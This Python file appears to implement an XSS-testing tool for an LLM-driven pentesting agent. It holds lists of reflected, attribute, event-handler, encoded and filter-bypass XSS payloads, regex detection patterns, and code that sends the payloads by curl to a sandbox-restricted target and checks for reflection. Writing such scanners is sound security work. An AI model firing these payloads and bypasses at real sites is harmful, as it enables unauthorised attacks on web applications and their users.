"""
XSS (Cross-Site Scripting) Testing Tool for Cyber-DGM
Automated XSS vulnerability detection with safety validation.
"""

import subprocess
import urllib.parse
import re
import html
from typing import Optional, List, Dict, Any
import sys
import os

# Add parent directory to path for imports
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from utils.safety_checks import (
    safe_target_check,
    SafetyValidationError
)


# XSS Payloads by context
XSS_PAYLOADS = {
    "basic": [
        "<script>alert('XSS')</script>",
        "<script>alert(1)</script>",
        "<img src=x onerror=alert('XSS')>",
        "<svg onload=alert('XSS')>",
        "<body onload=alert('XSS')>",
        '"><script>alert(String.fromCharCode(88,83,83))</script>',
        "';alert(String.fromCharCode(88,83,83))//",
    ],
    "attribute": [
        '" onmouseover="alert(\'XSS\')"',
        "' onmouseover='alert(1)'",
        '" onfocus="alert(\'XSS\')" autofocus="',
        "' onclick='alert(1)'",
        '" onload="alert(\'XSS\')"',
    ],
    "event_handlers": [
        "<img src=x onerror=alert(1)>",
        "<svg/onload=alert(1)>",
        "<body onload=alert(1)>",
        "<input onfocus=alert(1) autofocus>",
        "<marquee onstart=alert(1)>",
        "<video><source onerror=alert(1)>",
        "<audio src=x onerror=alert(1)>",
    ],
    "encoded": [
        "&lt;script&gt;alert('XSS')&lt;/script&gt;",
        "&#60;script&#62;alert(1)&#60;/script&#62;",
        "\\x3cscript\\x3ealert(1)\\x3c/script\\x3e",
        "%3Cscript%3Ealert(1)%3C/script%3E",
    ],
    "bypass": [
        "<ScRiPt>alert('XSS')</ScRiPt>",
        "<scr<script>ipt>alert('XSS')</scr</script>ipt>",
        "<script>alert(String.fromCharCode(88,83,83))</script>",
        "<script>eval(atob('YWxlcnQoMSk='))</script>",
        "javas\tcript:alert(1)",
        "javascript:alert(1)//",
    ],
    "dom_based": [
        "#<script>alert(1)</script>",
        "javascript:alert(document.domain)",
        "data:text/html,<script>alert(1)</script>",
    ],
}

# XSS Detection patterns
XSS_DETECTION_PATTERNS = [
    r'<script[^>]*>.*?</script>',
    r'<img[^>]+onerror\s*=',
    r'<svg[^>]+onload\s*=',
    r'<[^>]+on\w+\s*=',
    r'javascript:',
    r'expression\s*\(',
    r'eval\s*\(',
]


def tool_info() -> dict:
    """Return tool metadata for the LLM."""
    return {
        "name": "xss_test",
        "description": """Cross-Site Scripting (XSS) vulnerability testing tool.

CAPABILITIES:
- Reflected XSS detection
- Stored XSS detection
- DOM-based XSS detection
- Filter bypass techniques
- Multiple encoding tests

SAFETY: Only tests URLs within the authorized sandbox network.

CONTEXTS:
- 'basic': Basic script injection
- 'attribute': Attribute-based injection
- 'event': Event handler injection
- 'encoded': Encoded payload testing
- 'bypass': Filter bypass techniques
- 'all': Test all contexts

EXAMPLES:
- Basic test: xss_test(url="http://172.28.0.20/search.php", param="q")
- Full test: xss_test(url="http://172.28.0.20/comment.php", param="text", context="all")
- POST test: xss_test(url="http://172.28.0.20/post", param="content", method="POST")
""",
        "input_schema": {
            "type": "object",
            "properties": {
                "url": {
                    "type": "string",
                    "description": "Target URL"
                },
                "param": {
                    "type": "string",
                    "description": "Parameter name to test"
                },
                "context": {
                    "type": "string",
                    "enum": ["basic", "attribute", "event", "encoded", "bypass", "all"],
                    "description": "XSS context to test. Default: basic"
                },
                "method": {
                    "type": "string",
                    "enum": ["GET", "POST"],
                    "description": "HTTP method. Default: GET"
                },
                "data": {
                    "type": "string",
                    "description": "Additional POST data"
                }
            },
            "required": ["url", "param"]
        }
    }


def extract_hostname(url: str) -> str:
    """Extract hostname from URL."""
    parsed = urllib.parse.urlparse(url)
    return parsed.netloc.split(':')[0]


def make_request(
    url: str,
    method: str = "GET",
    data: Optional[str] = None,
    timeout: int = 10
) -> Dict[str, Any]:
    """Make an HTTP request using curl."""
    cmd = ["curl", "-s", "-i", "-L", "--max-time", str(timeout)]

    if method == "POST":
        cmd.extend(["-X", "POST"])
        if data:
            cmd.extend(["-d", data])

    cmd.extend(["-A", "Mozilla/5.0 (compatible; CyberDGM/1.0)"])
    cmd.append(url)

    try:
        result = subprocess.run(
            cmd,
            capture_output=True,
            text=True,
            timeout=timeout + 5
        )

        output = result.stdout
        parts = output.split("\r\n\r\n", 1)
        body = parts[1] if len(parts) > 1 else output

        # Parse status
        status_match = re.search(r'HTTP/\d\.?\d?\s+(\d+)', parts[0] if parts else "")
        status = int(status_match.group(1)) if status_match else 0

        return {"status": status, "body": body, "error": None}
    except Exception as e:
        return {"status": 0, "body": "", "error": str(e)}


def build_injection_url(base_url: str, param: str, payload: str) -> str:
    """Build URL with injected XSS payload."""
    parsed = urllib.parse.urlparse(base_url)
    query_params = urllib.parse.parse_qs(parsed.query)
    query_params[param] = [payload]

    new_query = urllib.parse.urlencode(query_params, doseq=True, safe='')
    return urllib.parse.urlunparse(
        (parsed.scheme, parsed.netloc, parsed.path, parsed.params, new_query, parsed.fragment)
    )


def check_xss_reflection(payload: str, response_body: str) -> Dict[str, Any]:
    """
    Check if XSS payload is reflected in the response.

    Returns:
        Dictionary with reflection details
    """
    result = {
        "reflected": False,
        "encoded": False,
        "context": None,
        "details": ""
    }

    # Check for exact reflection
    if payload in response_body:
        result["reflected"] = True
        result["context"] = "exact"
        result["details"] = "Payload reflected without encoding"
        return result

    # Check for HTML-decoded reflection
    decoded_payload = html.unescape(payload)
    if decoded_payload in response_body:
        result["reflected"] = True
        result["context"] = "html_decoded"
        result["details"] = "Payload reflected after HTML decoding"
        return result

    # Check for URL-decoded reflection
    url_decoded = urllib.parse.unquote(payload)
    if url_decoded in response_body and url_decoded != payload:
        result["reflected"] = True
        result["context"] = "url_decoded"
        result["details"] = "Payload reflected after URL decoding"
        return result

    # Check if payload was HTML-encoded (safe)
    escaped = html.escape(payload)
    if escaped in response_body:
        result["encoded"] = True
        result["details"] = "Payload was properly HTML-encoded"
        return result

    return result


def analyze_context(response_body: str, payload: str) -> str:
    """Analyze where the payload appears in the response."""
    contexts = []

    # Check if in script tag
    if re.search(r'<script[^>]*>.*?' + re.escape(payload) + r'.*?</script>', response_body, re.DOTALL | re.IGNORECASE):
        contexts.append("script_block")

    # Check if in attribute
    if re.search(r'["\'][^"\']*' + re.escape(payload), response_body):
        contexts.append("attribute")

    # Check if in HTML content
    if re.search(r'>[^<]*' + re.escape(payload) + r'[^<]*<', response_body):
        contexts.append("html_content")

    # Check if in comment
    if re.search(r'<!--.*?' + re.escape(payload) + r'.*?-->', response_body, re.DOTALL):
        contexts.append("comment")

    return ", ".join(contexts) if contexts else "unknown"


def test_xss_payloads(
    url: str,
    param: str,
    payloads: List[str],
    method: str = "GET",
    data: Optional[str] = None
) -> List[Dict]:
    """Test a list of XSS payloads."""
    results = []

    for payload in payloads[:8]:  # Limit to prevent excessive requests
        if method == "GET":
            test_url = build_injection_url(url, param, payload)
            response = make_request(test_url, method)
        else:
            test_data = f"{param}={urllib.parse.quote(payload)}"
            if data:
                test_data = f"{data}&{test_data}"
            response = make_request(url, method, data=test_data)

        if response["error"]:
            continue

        reflection = check_xss_reflection(payload, response["body"])

        if reflection["reflected"]:
            context = analyze_context(response["body"], payload)
            results.append({
                "payload": payload,
                "reflected": True,
                "encoded": False,
                "context": context,
                "reflection_type": reflection["context"],
                "vulnerable": True
            })
        elif reflection["encoded"]:
            results.append({
                "payload": payload,
                "reflected": False,
                "encoded": True,
                "context": "sanitized",
                "vulnerable": False
            })

    return results


def tool_function(
    url: str,
    param: str,
    context: str = "basic",
    method: str = "GET",
    data: Optional[str] = None
) -> str:
    """
    Test for XSS vulnerabilities.

    Args:
        url: Target URL
        param: Parameter to test
        context: XSS context to test
        method: HTTP method
        data: POST data

    Returns:
        Test results
    """
    try:
        # Safety validation
        hostname = extract_hostname(url)
        safe_target_check(hostname)

        results = [
            "=== XSS (Cross-Site Scripting) Test ===",
            f"Target: {url}",
            f"Parameter: {param}",
            f"Method: {method}",
            f"Context: {context}",
            ""
        ]

        vulnerabilities = []
        contexts_to_test = []

        if context == "all":
            contexts_to_test = ["basic", "attribute", "event_handlers", "encoded", "bypass"]
        elif context == "event":
            contexts_to_test = ["event_handlers"]
        else:
            contexts_to_test = [context]

        for ctx in contexts_to_test:
            payloads = XSS_PAYLOADS.get(ctx, XSS_PAYLOADS["basic"])
            results.append(f"--- Testing: {ctx} ({len(payloads)} payloads) ---")

            vulns = test_xss_payloads(url, param, payloads, method, data)

            vulnerable_count = sum(1 for v in vulns if v.get("vulnerable"))
            if vulnerable_count > 0:
                vulnerabilities.extend([v for v in vulns if v.get("vulnerable")])
                for v in vulns:
                    if v.get("vulnerable"):
                        results.append(f"  [VULNERABLE] Reflected XSS")
                        results.append(f"    Payload: {v['payload'][:50]}...")
                        results.append(f"    Context: {v['context']}")
                        results.append(f"    Reflection: {v['reflection_type']}")
            else:
                sanitized = sum(1 for v in vulns if v.get("encoded"))
                if sanitized > 0:
                    results.append(f"  Payloads properly sanitized ({sanitized} tests)")
                else:
                    results.append(f"  No reflection detected")

        # Summary
        results.append("")
        results.append("=== Summary ===")
        if vulnerabilities:
            results.append(f"VULNERABLE: Found {len(vulnerabilities)} potential XSS vulnerability(ies)")
            results.append("Recommendation: Implement proper output encoding and CSP headers")
        else:
            results.append("No XSS vulnerabilities detected with tested payloads")
            results.append("Note: Manual testing may still be required")

        return "\n".join(results)

    except SafetyValidationError as e:
        return f"SECURITY ERROR: {str(e)}\nTarget must be within sandbox network"
    except Exception as e:
        return f"Error during XSS test: {str(e)}"


def _test():
    """Test the xss_test tool."""
    print("Testing xss_test tool...")

    info = tool_info()
    print(f"Tool: {info['name']}")

    # Test safety
    result = tool_function("http://8.8.8.8/search.php", "q")
    print(f"Safety test: {'BLOCKED' if 'SECURITY ERROR' in result else 'FAILED'}")


if __name__ == "__main__":
    _test()
